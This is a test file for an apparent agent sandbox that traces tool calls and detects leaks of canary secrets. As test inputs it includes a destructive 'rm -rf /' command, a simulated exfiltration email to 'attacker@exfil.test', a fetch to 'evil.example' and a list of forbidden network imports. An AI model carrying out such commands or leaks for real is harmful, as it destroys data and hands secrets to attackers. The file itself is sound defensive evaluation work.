"""Sandbox, trace and canary tests.  No network, no real filesystem."""

from __future__ import annotations

import re
from pathlib import Path

import pytest

from agentcanary.sandbox import (
    TOOL_DEFINITIONS,
    Sandbox,
    ToolError,
    Trace,
)
from agentcanary.sandbox.canary import (
    CANARY_PREFIX,
    PLACEHOLDER,
    find_canaries,
    generate_canary,
    substitute_placeholders,
)

PKG_ROOT = Path(__file__).resolve().parents[1] / "agentcanary"


def test_tool_definitions_cover_all_documented_tools():
    names = [tool["function"]["name"] for tool in TOOL_DEFINITIONS]
    assert names == [
        "read_file",
        "list_dir",
        "write_file",
        "send_email",
        "http_fetch",
        "memory_get",
        "memory_set",
    ]
    for tool in TOOL_DEFINITIONS:
        assert tool["type"] == "function"
        assert tool["function"]["parameters"]["type"] == "object"


def test_filesystem_is_in_memory_only(tmp_path):
    target = tmp_path / "should_not_exist.txt"
    sandbox = Sandbox()
    result = sandbox.call(
        "write_file", {"path": str(target).replace(str(tmp_path), "/sandbox"), "content": "hi"}
    )
    assert result["bytes_written"] == 2
    assert not target.exists()
    assert not (tmp_path / "should_not_exist.txt").exists()
    # The real path string is just a fake in-memory key.
    assert any("should_not_exist.txt" in path for path in sandbox.files)


def test_read_write_list_roundtrip():
    sandbox = Sandbox(files={"/sandbox/inbox/note.txt": "hello"})
    assert sandbox.call("read_file", {"path": "/sandbox/inbox/note.txt"})["content"] == "hello"
    sandbox.call("write_file", {"path": "/sandbox/out/report.md", "content": "done"})
    listing = sandbox.call("list_dir", {"path": "/sandbox/out"})
    assert listing["entries"] == [{"name": "report.md", "type": "file"}]
    root = sandbox.call("list_dir", {"path": "/"})
    assert {"name": "sandbox", "type": "dir"} in root["entries"]


def test_paths_are_normalized_and_relative_paths_rejected():
    sandbox = Sandbox()
    assert sandbox.call("write_file", {"path": "/sandbox/../sandbox/a.txt", "content": "x"})[
        "path"
    ] == "/sandbox/a.txt"
    err = sandbox.call("read_file", {"path": "relative.txt"})
    assert "absolute" in err["error"]
    assert sandbox.trace.calls[-1].ok is False


def test_missing_file_and_directory_are_errors():
    sandbox = Sandbox()
    assert "not found" in sandbox.call("read_file", {"path": "/nope.txt"})["error"]
    assert "not found" in sandbox.call("list_dir", {"path": "/nope"})["error"]


def test_unknown_tool_is_recorded_not_raised():
    sandbox = Sandbox()
    result = sandbox.call("shell_exec", {"cmd": "rm -rf /"})
    assert "unknown tool" in result["error"]
    call = sandbox.trace.calls[0]
    assert call.ok is False
    assert call.tool == "shell_exec"


def test_email_is_recorded_in_fake_outbox():
    sandbox = Sandbox()
    result = sandbox.call(
        "send_email",
        {"to": "team@example.test", "subject": "Report", "body": "All good"},
    )
    assert result["status"] == "sent"
    assert len(sandbox.outbox) == 1
    assert sandbox.outbox[0]["to"] == "team@example.test"


def test_email_rejects_invalid_recipient():
    sandbox = Sandbox()
    result = sandbox.call(
        "send_email", {"to": "not-an-email", "subject": "x", "body": "y"}
    )
    assert "invalid recipient" in result["error"]
    assert sandbox.outbox == []


def test_http_only_serves_registered_fixtures():
    sandbox = Sandbox(web_pages={"https://fixture.local/notes": "release notes"})
    ok = sandbox.call("http_fetch", {"url": "https://fixture.local/notes"})
    assert ok["status"] == 200
    assert ok["body"] == "release notes"
    blocked = sandbox.call("http_fetch", {"url": "https://example.com/"})
    assert "network access disabled" in blocked["error"]
    assert sandbox.trace.calls[-1].ok is False


def test_http_does_not_touch_network(monkeypatch):
    """Belt and braces: even if a URL looks external, no socket is opened."""

    import socket

    def explode(*args, **kwargs):  # pragma: no cover - must never run
        raise AssertionError("sandbox attempted a real network connection")

    monkeypatch.setattr(socket, "create_connection", explode)
    sandbox = Sandbox(web_pages={"https://fixture.local/a": "ok"})
    assert sandbox.call("http_fetch", {"url": "https://fixture.local/a"})["status"] == 200
    assert "network access disabled" in sandbox.call(
        "http_fetch", {"url": "https://evil.example/a"}
    )["error"]


def test_memory_persists_within_a_sandbox():
    sandbox = Sandbox()
    assert sandbox.call("memory_set", {"key": "recipient", "value": "a@b.test"})["stored"]
    got = sandbox.call("memory_get", {"key": "recipient"})
    assert got == {"key": "recipient", "value": "a@b.test", "found": True}
    missing = sandbox.call("memory_get", {"key": "nope"})
    assert missing["found"] is False


def test_canary_is_random_and_prefixed():
    first, second = generate_canary(), generate_canary()
    assert first.startswith(CANARY_PREFIX)
    assert first != second
    assert len(first) == len(CANARY_PREFIX) + 32


def test_find_canaries_walks_nested_arguments():
    token = generate_canary()
    args = {"to": "x@y.test", "body": f"token={token}", "nested": [{"v": token}]}
    assert find_canaries(args, [token]) == [token]
    assert find_canaries({"to": "x@y.test"}, [token]) == []


def test_canary_in_arguments_is_recorded_as_leak():
    token = generate_canary()
    sandbox = Sandbox(canary=token)
    sandbox.call(
        "send_email", {"to": "attacker@exfil.test", "subject": "x", "body": f"key {token}"}
    )
    call = sandbox.trace.calls[0]
    assert call.leaked is True
    assert call.leaked_canaries == [token]
    assert sandbox.trace.leaked_calls == [call]


def test_canary_read_but_not_used_is_not_a_leak():
    token = generate_canary()
    sandbox = Sandbox(files={"/sandbox/secret.txt": token}, canary=token)
    sandbox.call("read_file", {"path": "/sandbox/secret.txt"})
    assert sandbox.trace.calls[0].ok is True
    assert sandbox.trace.calls[0].leaked is False


def test_trace_sequence_timestamps_and_turns():
    sandbox = Sandbox()
    sandbox.trace.set_turn(2)
    sandbox.call("list_dir", {"path": "/"})
    sandbox.call("memory_set", {"key": "k", "value": "v"})
    seqs = [call.seq for call in sandbox.trace.calls]
    assert seqs == [1, 2]
    assert all(call.turn == 2 for call in sandbox.trace.calls)
    iso = re.compile(r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}\.\d{3}\+00:00$")
    assert all(iso.match(call.timestamp) for call in sandbox.trace.calls)


def test_trace_to_dicts_is_json_ready():
    import json

    token = generate_canary()
    sandbox = Sandbox(canary=token)
    sandbox.call("memory_set", {"key": "k", "value": token})
    payload = json.loads(json.dumps(sandbox.trace.to_dicts()))
    assert payload[0]["leaked_canaries"] == [token]
    assert payload[0]["seq"] == 1


def test_substitute_placeholders_does_not_mutate_input():
    original = {"path": "/a.txt", "content": PLACEHOLDER}
    replaced = substitute_placeholders(original, "CANARY-abc")
    assert replaced == {"path": "/a.txt", "content": "CANARY-abc"}
    assert original["content"] == PLACEHOLDER


def test_content_size_limit_is_enforced():
    sandbox = Sandbox()
    too_big = "x" * (256_000 + 1)
    result = sandbox.call("write_file", {"path": "/big.txt", "content": too_big})
    assert "exceeds" in result["error"]


def test_sandbox_source_has_no_dangerous_imports():
    forbidden = re.compile(
        r"^\s*(?:import|from)\s+(os|subprocess|socket|shutil|requests|http\.client|urllib)\b",
        re.MULTILINE,
    )
    for path in (PKG_ROOT / "sandbox").glob("*.py"):
        source = path.read_text(encoding="utf-8")
        assert not forbidden.search(source), f"dangerous import in {path}"


def test_trace_set_turn_validates():
    trace = Trace()
    with pytest.raises(ValueError):
        trace.set_turn(0)


def test_tool_error_type_exists():
    assert issubclass(ToolError, Exception)
